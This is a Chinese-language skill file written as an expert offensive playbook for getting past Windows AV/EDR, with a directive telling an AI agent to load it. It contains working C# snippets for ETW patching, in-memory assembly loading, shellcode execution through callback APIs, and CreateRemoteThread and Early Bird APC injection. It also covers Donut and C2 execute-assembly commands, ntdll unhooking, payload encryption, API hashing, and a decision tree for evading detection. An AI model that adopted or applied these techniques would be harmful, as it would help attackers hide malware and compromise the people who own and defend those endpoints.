---
name: windows-av-evasion
description: >-
  Windows 平台上的 AV/EDR 规避手册。当在 Windows 端点绕过 AMSI、ETW、.NET 程序集检测、shellcode 执行、进程注入、API hooking 以及基于特征的检测时使用。
---

# SKILL: AV/EDR 规避 — 专家攻击手册

> **AI 加载指令**：Windows 平台上的专家级 AV/EDR 规避技术。涵盖 AMSI 绕过、ETW 绕过、.NET 程序集加载、shellcode 执行、进程注入、unhooking、payload 加密以及特征规避。基础模型容易遗漏针对检测的绕过链以及 syscall 层面的规避细节。

## 0. 相关路由

深入之前，考虑加载：

- [windows-privilege-escalation](../windows-privilege-escalation/SKILL.md) — 当提权工具被 AV 拦截时
- [windows-lateral-movement](../windows-lateral-movement/SKILL.md) — 当横向移动工具触发 EDR 时
- [active-directory-kerberos-attacks](../active-directory-kerberos-attacks/SKILL.md) — 当 Rubeus/Mimikatz 被检测时
- [active-directory-acl-abuse](../active-directory-acl-abuse/SKILL.md) — 非二进制 AD 攻击（对 AV 敏感度较低）

### 高级参考

当你需要以下内容时，也请加载 [AMSI_BYPASS_TECHNIQUES.md](./AMSI_BYPASS_TECHNIQUES.md)：
- 详细的 AMSI 绕过代码模式（内存 patching、反射）
- PowerShell 专用 AMSI 绕过
- .NET AMSI 绕过技术

---

## 1. AMSI 绕过概览

AMSI（Antimalware Scan Interface）在运行时检查 PowerShell、.NET、VBScript、JScript 和 Office 宏。

### AMSI 绕过关键类别

| 类别 | 方法 | 检测风险 | 持久性 |
|---|---|---|---|
| 内存 patching | Patch `AmsiScanBuffer`（位于 `amsi.dll`） | 中 | 按进程 |
| 反射 | 通过 .NET 反射修改 AMSI 初始化标志 | 中 | 按会话 |
| 字符串混淆 | 编码/拆分 AMSI 触发字符串 | 低 | 按 payload |
| PowerShell 降级 | 强制使用 PS v2（无 AMSI） | 低 | 按会话 |
| CLM 绕过 | 逃逸受限语言模式 | 中 | 按会话 |
| COM 劫持 | 重定向 AMSI COM 服务器 | 低 | 按用户 |

### 快速 AMSI 绕过（单行命令）

```powershell
# PowerShell v2 downgrade (if .NET 2.0 available — no AMSI in v2)
powershell -Version 2

# Reflection-based (set amsiInitFailed = true)
# Obfuscated to avoid static detection — see AMSI_BYPASS_TECHNIQUES.md for full patterns
```

---

## 2. ETW 绕过

ETW（Event Tracing for Windows）向 EDR 提供遥测数据。Patch `EtwEventWrite` 可阻止 .NET 程序集加载事件。

### Patch EtwEventWrite

```csharp
// C# — patch EtwEventWrite to return immediately
var ntdll = GetModuleHandle("ntdll.dll");
var etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
// Write: ret (0xC3) to first byte
VirtualProtect(etwAddr, 1, 0x40, out uint oldProtect);
Marshal.WriteByte(etwAddr, 0xC3);
VirtualProtect(etwAddr, 1, oldProtect, out _);
```

### PowerShell ETW 绕过

```powershell
# Disable Script Block Logging (ETW provider)
[Reflection.Assembly]::LoadWithPartialName('System.Management.Automation')
# Set internal field to disable ETW tracing
```

---

## 3. .NET 程序集加载

### 内存中 Assembly.Load

```csharp
byte[] assemblyBytes = File.ReadAllBytes("tool.exe");
// Or download from URL, decrypt from resource
Assembly assembly = Assembly.Load(assemblyBytes);
assembly.EntryPoint.Invoke(null, new object[] { args });
```

### Donut — 将 .NET 程序集转换为 Shellcode

```bash
# Generate shellcode from .NET EXE
donut -f tool.exe -o payload.bin -a 2 -c ToolNamespace.Program -m Main

# With parameters
donut -f Rubeus.exe -o rubeus.bin -a 2 -p "kerberoast /outfile:tgs.txt"

# Then load shellcode via any injection technique (§5)
```

### execute-assembly（C2 框架）

```
# Cobalt Strike
execute-assembly /path/to/Rubeus.exe kerberoast

# Sliver
execute-assembly /path/to/SharpHound.exe -c all

# Havoc
dotnet inline-execute /path/to/tool.exe args
```

---

## 4. SHELLCODE 执行技术

### VirtualAlloc + 回调（避免 CreateThread）

```csharp
IntPtr addr = VirtualAlloc(IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
Marshal.Copy(sc, 0, addr, sc.Length);
// Use callback API instead of CreateThread (less monitored)
EnumWindows(addr, IntPtr.Zero);
```

**用于 shellcode 执行的回调 API**：`EnumWindows`、`EnumChildWindows`、`EnumFonts`、`EnumDesktops`、`CertEnumSystemStore`、`EnumDateFormats` — 它们都接受可指向 shellcode 的函数指针。

---

## 5. 进程注入技术

| 技术 | 使用的 API | 检测风险 | 备注 |
|---|---|---|---|
| **CreateRemoteThread** | OpenProcess, VirtualAllocEx, WriteProcessMemory, CreateRemoteThread | 高 | 经典，被大量监控 |
| **NtMapViewOfSection** | NtCreateSection, NtMapViewOfSection | 中 | 共享内存，较少见 |
| **Process Hollowing** | CreateProcess (SUSPENDED), NtUnmapViewOfSection, WriteProcessMemory, ResumeThread | 中 | 替换进程映像 |
| **Thread Hijacking** | SuspendThread, SetThreadContext, ResumeThread | 中 | 修改已有线程 |
| **Early Bird** | CreateProcess (SUSPENDED), QueueUserAPC, ResumeThread | 低-中 | 在主线程之前执行 APC |
| **Phantom DLL Hollowing** | 映射 DLL section，用 shellcode 覆盖 | 低 | 利用合法 DLL 映射 |
| **Module Stomping** | LoadLibrary，覆盖 .text section | 低 | 由合法 DLL 背书 |
| **Transacted Hollowing** | NtCreateTransaction, NtCreateSection | 低 | 无可疑内存分配 |

### CreateRemoteThread（基础模式）

```csharp
IntPtr hProcess = OpenProcess(0x001F0FFF, false, targetPid);
IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
WriteProcessMemory(hProcess, addr, sc, (uint)sc.Length, out _);
CreateRemoteThread(hProcess, IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
```

### Early Bird APC 注入

```csharp
// Create suspended process
STARTUPINFO si = new STARTUPINFO();
PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
CreateProcess(null, "C:\\Windows\\System32\\svchost.exe", ..., CREATE_SUSPENDED, ..., ref si, ref pi);

// Allocate and write shellcode
IntPtr addr = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
WriteProcessMemory(pi.hProcess, addr, sc, (uint)sc.Length, out _);

// Queue APC to main thread (runs before main entry point)
QueueUserAPC(addr, pi.hThread, IntPtr.Zero);
ResumeThread(pi.hThread);
```

---

## 6. UNHOOKING — 绕过 EDR API Hooks

### 直接系统调用（SysWhispers / HellsGate）

EDR 会 hook `ntdll.dll` 函数。直接系统调用通过直接调用内核来绕过 hook。

```
Normal: User code → ntdll.dll (HOOKED) → kernel
Direct: User code → syscall instruction → kernel (bypasses hook)
```

| 工具 | 方法 | 备注 |
|---|---|---|
| **SysWhispers2/3** | 编译期 syscall stub | 静态 syscall 编号 |
| **HellsGate** | 运行时解析 syscall 编号 | 动态，更难检测 |
| **HalosGate** | 从相邻未 hook 的 syscall 解析 | 处理部分 hook |
| **TartarusGate** | 扩展版 HalosGate | 更稳健的解析 |

### 全新的 ntdll 副本

```csharp
// Read clean ntdll.dll from disk
byte[] cleanNtdll = File.ReadAllBytes(@"C:\Windows\System32\ntdll.dll");
// Or from KnownDlls: \KnownDlls\ntdll.dll
// Or from suspended process (create sacrificial process, read its ntdll)

// Overwrite hooked .text section with clean copy
// → All EDR hooks in ntdll are removed
```

### 间接系统调用

```
// Instead of: syscall (in your code — suspicious)
// Do: jump to syscall instruction inside ntdll.dll (legitimate location)
// The ret address on stack points to ntdll.dll, not your code
```

---

## 7. PAYLOAD 加密与混淆

### 加密方法

```csharp
// AES encryption (preferred)
using Aes aes = Aes.Create();
aes.Key = key; aes.IV = iv;
byte[] encrypted = aes.CreateEncryptor().TransformFinalBlock(shellcode, 0, shellcode.Length);

// XOR (simple, fast)
for (int i = 0; i < shellcode.Length; i++)
    shellcode[i] ^= key[i % key.Length];

// RC4 (stream cipher, simple implementation)
```

### 睡眠混淆

在睡眠期间加密内存中的 shellcode，以规避内存扫描器。

| 技术 | 方法 |
|---|---|
| **Ekko** | ROP 链 → 睡眠期间加密堆/栈 |
| **Foliage** | 基于 APC 的睡眠并加密内存 |
| **DeathSleep** | 睡眠期间进行线程注销 |

### 分阶段加载

```
Stage 1: Small, encrypted loader (evades static analysis)
Stage 2: Download actual payload at runtime (encrypted)
Stage 3: Decrypt in memory → execute
```

---

## 8. 特征规避

### 字符串加密

```csharp
// Avoid plaintext API names, URLs, tool names
// Use encrypted strings, decrypt at runtime
string decrypted = Decrypt(encryptedApiName);
IntPtr funcPtr = GetProcAddress(GetModuleHandle("kernel32.dll"), decrypted);
```

### API Hashing

```csharp
// Resolve API by hash instead of name (avoids string detection)
// Hash "VirtualAlloc" → 0x91AFCA54
IntPtr func = GetProcAddressByHash(module, 0x91AFCA54);
```

### 元数据移除

```bash
# Strip .NET metadata
ConfuserEx / .NET Reactor / Obfuscar

# Remove PE metadata (timestamps, rich header, debug info)
# Modify compilation timestamps
# Strip PDB paths
```

### C2 框架规避

| 框架 | 关键规避特性 |
|---|---|
| **Cobalt Strike** | Malleable C2 profile、HTTP/S 流量整形、睡眠抖动、PE 规避 |
| **Sliver** | 多协议（mTLS、WireGuard、DNS）、无 stager、内置混淆 |
| **Havoc** | 间接 syscall、睡眠混淆、module stomping |
| **Brute Ratel** | Badger agent、syscall 规避、内置 ETW/AMSI 绕过 |

---

## 9. AV/EDR 规避决策树

```
Need to execute tool/payload on protected host
│
├── PowerShell-based payload?
│   ├── AMSI blocking? → AMSI bypass first (§1)
│   │   ├── .NET 2.0 available? → PS v2 downgrade (no AMSI)
│   │   ├── Memory patch AmsiScanBuffer
│   │   └── Reflection-based bypass
│   ├── Script Block Logging? → ETW bypass (§2)
│   └── Constrained Language Mode? → CLM bypass or switch to C#
│
├── .NET assembly (Rubeus, SharpHound, etc.)?
│   ├── Direct execution blocked?
│   │   ├── In-memory Assembly.Load (§3)
│   │   ├── Convert to shellcode with Donut (§3)
│   │   └── Use C2 execute-assembly (§3)
│   └── Still detected?
│       ├── Obfuscate assembly (ConfuserEx)
│       ├── Modify source + recompile
│       └── Use BOFs (Beacon Object Files) if CS
│
├── Shellcode execution needed?
│   ├── Basic → VirtualAlloc + callback (§4)
│   ├── Need injection → choose technique by OPSEC (§5)
│   │   ├── Low detection needed → module stomping or phantom DLL
│   │   ├── Medium → early bird APC or NtMapViewOfSection
│   │   └── Quick and dirty → CreateRemoteThread
│   └── Memory scanners detect payload?
│       ├── Encrypt payload → decrypt only at execution (§7)
│       └── Sleep obfuscation (Ekko/Foliage) (§7)
│
├── EDR hooking ntdll.dll?
│   ├── Direct syscalls (SysWhispers3/HellsGate) (§6)
│   ├── Fresh ntdll copy from disk/KnownDlls (§6)
│   └── Indirect syscalls (return to ntdll instruction) (§6)
│
├── Signature detection?
│   ├── Known tool signature → modify + recompile
│   ├── String-based → string encryption / API hashing (§8)
│   ├── PE metadata → strip/modify (§8)
│   └── Behavioral → change execution flow, add junk code
│
└── All local evasion fails?
    ├── Use Living-off-the-Land (LOLBins): certutil, mshta, regsvr32
    ├── Use legitimate admin tools (PsExec, WMI, WinRM)
    └── Switch to fileless / memory-only techniques
```
